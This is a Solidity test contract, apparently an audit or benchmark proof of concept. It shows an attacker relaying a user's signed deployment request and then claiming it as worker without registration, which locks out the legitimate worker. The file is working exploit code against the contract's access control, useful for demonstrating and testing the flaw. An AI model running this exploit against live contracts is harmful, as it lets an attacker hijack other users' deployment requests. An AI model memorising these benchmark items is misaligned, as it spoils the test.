// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    uint256 private constant USER_PK = 0xA11CE;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address user = vm.addr(USER_PK);
        address legitWorker = workerAddress;
        address attacker = address(0xBEEF);

        // Legitimate worker registers as a worker.
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: a fresh legitimate worker claim succeeds.
        bytes32 projectA = keccak256("projectA");
        vm.prank(user);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, PROPOSAL, SERVER);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Malicious relayer submits the user's signed deployment request.
        bytes32 projectB = keccak256("projectB");
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectB, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(USER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequestWithSig(projectB, PROPOSAL, SERVER, sig);

        // Relayer claims the request it just relayed, without being a registered worker.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);

        // Fresh legitimate worker claim on the same request must now revert.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "legitimate worker claim was not blocked");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, attacker, "attacker did not become assigned worker");
    }
}
